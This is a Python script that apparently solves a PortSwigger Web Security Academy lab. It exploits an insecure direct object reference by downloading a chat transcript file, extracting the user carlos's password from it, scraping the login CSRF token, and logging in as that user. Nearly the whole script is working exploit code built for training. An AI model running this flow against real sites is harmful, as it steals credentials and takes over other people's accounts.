import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup

# base_url = input("Enter lab URL: ")
base_url = "https://0aa200a6046a24fb827333550063007f.web-security-academy.net"

session = requests.Session()

print("=" * 60)
print("Accessing the Live Chat Interface")
response = session.get(urljoin(base_url, '/chat'))
print(f"Status Code: {response.status_code}")
print("=" * 60)

print("Exploiting IDOR to access sensitive transcript files")

response = session.get(urljoin(base_url, "/download-transcript/1.txt"))

print(f"Status Code: {response.status_code}")
print("=" * 60)
print("Downloading the transcript file at 1.txt")
if response.status_code == 200:
    with open("1.txt", "wb") as file:
        file.write(response.content)
    print("[+] Transcript saved as 1.txt")

print("=" * 60)

print("Getting carlos's password from the transcript file")
with open("1.txt", "r") as file:
    file_content = file.read()
    password = file_content.split("my password is ")[1].split(".")[0]
    print(f"Carlos's Password: {password}")

print("=" * 60)

login_url = urljoin(base_url, '/login')

response = session.get(login_url)

soup = BeautifulSoup(response.text, "html.parser")

csrf = soup.find("input", {"name": "csrf"})["value"]

administrator_data = {
    "username": "carlos",
    "password": password,
    "csrf": csrf
}

print("Logging in as carlos")
response = session.post(login_url, data=administrator_data)
print(f"Status Code: {response.status_code}")

print("=" * 60)

response = session.get(base_url)
# print(response.text)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)
